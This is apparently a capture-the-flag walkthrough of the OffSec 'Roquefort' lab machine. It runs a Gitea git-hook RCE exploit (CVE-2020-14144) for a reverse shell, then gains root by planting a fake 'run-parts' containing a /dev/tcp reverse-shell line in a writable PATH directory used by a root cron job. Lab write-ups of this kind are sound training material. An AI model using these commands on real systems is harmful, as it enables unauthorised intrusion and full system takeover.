## Initial Foothold

Port scan `192.168.189.67`
```
PORT     STATE SERVICE VERSION
21/tcp   open  ftp     ProFTPD 1.3.5b
22/tcp   open  ssh     OpenSSH 7.4p1 Debian 10+deb9u7 (protocol 2.0)
| ssh-hostkey: 
|   2048 aa:77:6f:b1:ed:65:b5:ad:14:64:40:d2:24:d3:9c:0d (RSA)
|   256 a9:b4:4f:61:2e:2d:9d:4c:48:15:fe:70:8e:fa:af:b3 (ECDSA)
|_  256 92:56:eb:af:c9:34:af:ea:a1:cf:9f:e1:90:dd:2f:61 (ED25519)
2222/tcp open  ssh     Dropbear sshd 2016.74 (protocol 2.0)
3000/tcp open  http?   Golang net/http server
| http-methods: 
|_  Supported Methods: GET HEAD
|_http-title: Gitea: Git with a cup of tea
| fingerprint-strings: 
|   GenericLines: 
|     HTTP/1.1 400 Bad Request
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|_    Request
```
Ports
- 21 (ftp) - password required for ftp anonymous
- 3000 (web) - Gitea Version: 1.7.5 page.
Googled Gitea 1.7.5 rce github. 
https://github.com/Mohnad-AL-saif/Gitea-Git-Hooks-RCE-CVE-2020-14144-
```
┌──(kali㉿kali)-[~/offsec/roquefort/Gitea-Git-Hooks-RCE-CVE-2020-14144-]
└─$ python3 exploit.py -t http://192.168.189.67:3000 -u test -p password123 -I 192.168.45.195 -P 4444

    _____ _ _______
   / ____(_)__   __|             CVE-2020-14144
  | |  __ _   | | ___  __ _
  | | |_ | |  | |/ _ \/ _` |     Authenticated Remote Code Execution
  | |__| | |  | |  __/ (_| |
   \_____|_|  |_|\___|\__,_|     Gitea versions >= 1.1.0 to <= 1.12.5

   [ Roquefort — OffSec Proving Grounds ]

[+] Starting exploit...
[-] Login failed for 'test'
```

Realised we need to create an account. So we did that with `test:password123` creds.
Next we failed to push some refs because we did not set git config.
```
┌──(kali㉿kali)-[~/offsec/roquefort/Gitea-Git-Hooks-RCE-CVE-2020-14144-]
└─$ python3 exploit.py -t http://192.168.189.67:3000 -u test -p password123 -I 192.168.45.195 -P 2000

    _____ _ _______
   / ____(_)__   __|             CVE-2020-14144
  | |  __ _   | | ___  __ _
  | | |_ | |  | |/ _ \/ _` |     Authenticated Remote Code Execution
  | |__| | |  | |  __/ (_| |
   \_____|_|  |_|\___|\__,_|     Gitea versions >= 1.1.0 to <= 1.12.5

   [ Roquefort — OffSec Proving Grounds ]

[+] Starting exploit...
[+] Logged in as 'test' (uid=1)
[+] Repository 'exploit' created successfully
[+] Git hook injected successfully

[*] Make sure your listener is running: nc -lvnp 2000
[*] Press Enter when your listener is ready...
hint: Using 'master' as the name for the initial branch. This default branch name
hint: will change to "main" in Git 3.0. To configure the initial branch name
hint: to use in all of your new repositories, which will suppress this warning,
hint: call:
hint:
hint:   git config --global init.defaultBranch <name>
hint:
hint: Names commonly chosen instead of 'master' are 'main', 'trunk' and
hint: 'development'. The just-created branch can be renamed via this command:
hint:
hint:   git branch -m <name>
hint:
hint: Disable this message with "git config set advice.defaultBranchName false"
Initialized empty Git repository in /tmp/tmpj5agyv7z/.git/
Author identity unknown

*** Please tell me who you are.

Run

  git config --global user.email "you@example.com"
  git config --global user.name "Your Name"

to set your account's default identity.
Omit --global to set the identity only in this repository.

fatal: unable to auto-detect email address (got 'kali@kali.(none)')
[*] Pushing trigger commit...
error: src refspec master does not match any
error: failed to push some refs to 'http://192.168.189.67:3000/test/exploit.git'
error: src refspec main does not match any                                                                                                                  
error: failed to push some refs to 'http://192.168.189.67:3000/test/exploit.git'
[+] Trigger pushed! Check your listener.                                                                                                                    

[+] Exploit completed!
[*] If no shell received, try manually:
    git clone http://192.168.189.67:3000/test/exploit
    cd exploit && echo x > t.txt && git add . && git commit -m x && git push

```

Added git config to fix above errors.
```
┌──(kali㉿kali)-[~/offsec/roquefort/Gitea-Git-Hooks-RCE-CVE-2020-14144-]
└─$ git config --global user.email "you@example.com"
git config --global user.name "kali"
```

Got reverse shell at penelope port 2222.
```
┌──(kali㉿kali)-[~/offsec/roquefort/Gitea-Git-Hooks-RCE-CVE-2020-14144-]
└─$ python3 exploit.py -t http://192.168.189.67:3000 -u test -p password123 -I 192.168.45.195 -P 2222

    _____ _ _______
   / ____(_)__   __|             CVE-2020-14144
  | |  __ _   | | ___  __ _
  | | |_ | |  | |/ _ \/ _` |     Authenticated Remote Code Execution
  | |__| | |  | |  __/ (_| |
   \_____|_|  |_|\___|\__,_|     Gitea versions >= 1.1.0 to <= 1.12.5

   [ Roquefort — OffSec Proving Grounds ]

[+] Starting exploit...
[+] Logged in as 'test' (uid=1)
[+] Repository 'exploit' created successfully
[+] Git hook injected successfully

[*] Make sure your listener is running: nc -lvnp 2222
[*] Press Enter when your listener is ready...
hint: Using 'master' as the name for the initial branch. This default branch name
hint: will change to "main" in Git 3.0. To configure the initial branch name
hint: to use in all of your new repositories, which will suppress this warning,
hint: call:
hint:
hint:   git config --global init.defaultBranch <name>
hint:
hint: Names commonly chosen instead of 'master' are 'main', 'trunk' and
hint: 'development'. The just-created branch can be renamed via this command:
hint:
hint:   git branch -m <name>
hint:
hint: Disable this message with "git config set advice.defaultBranchName false"
Initialized empty Git repository in /tmp/tmp6894wr06/.git/
[master (root-commit) a4ace7f] Initial commit
 1 file changed, 1 insertion(+)
 create mode 100644 README.md
[*] Pushing trigger commit...
Enumerating objects: 3, done.
Counting objects: 100% (3/3), done.
Writing objects: 100% (3/3), 242 bytes | 242.00 KiB/s, done.
Total 3 (delta 0), reused 0 (delta 0), pack-reused 0 (from 0)
To http://192.168.189.67:3000/test/exploit.git
 * [new branch]      master -> master
branch 'master' set up to track 'origin/master'.
[+] Trigger pushed! Check your listener.

[+] Exploit completed!
[*] If no shell received, try manually:
    git clone http://192.168.189.67:3000/test/exploit
    cd exploit && echo x > t.txt && git add . && git commit -m x && git push
```
## Privesc
- `sudo -l` - na
- Check SUID - na
- Check capabilities - na
- id - na

From linpeas.sh, 
we seem to able to write to /usr/local/bin. 
```
Interesting writable files owned by me or writable by everyone (not in Home) https://book.hacktricks.xyz/linux-hardening/privilege-escalation#writable-files
/dev/mqueue /dev/shme
/home/chloe
/run/lock
/tmp
/tmp/.font-unix
/tmp/.ICE-unix
/tmp/.Test-unix
/tmp/.X11-unix
/tmp/.XIM-unix
/usr/local/bin
/var
it/gitea
```

Under crontabs, we can see that root will eventually run a command that uses the ‘run-parts’ binary.
```
chloe@roquefort:/tmp$ cat /etc/crontab; ls -la /etc/cron.*
# /etc/crontab: system-wide crontab
# Unlike any other crontab you don't have to run the `crontab'
# command to install the new version when you edit this file
# and files in /etc/cron.d. These files also have username fields,
# that none of the other crontabs do.

SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# m h dom mon dow user  command
*/5 *   * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
47 6    * * 7   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
52 6    1 * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
```

We create run-parts with the below command. As the system searches for binaries in /usr/local/bin before /usr/bin, we can potentially write our own commands into the former, which will end up being the ones executed instead.
```
chloe@roquefort:/tmp$ nano run-parts
#!/bin/bash
/bin/sh -i >& /dev/tcp/192.168.45.195/22 0>&1

chloe@roquefort:/tmp$ cp run-parts /usr/local/bin
chloe@roquefort:/tmp$ chmod 777 /usr/local/bin/run-parts
```

Obtain root on penelope listener port 22 after 5minutes.
```
root@roquefort:/# cd /root
```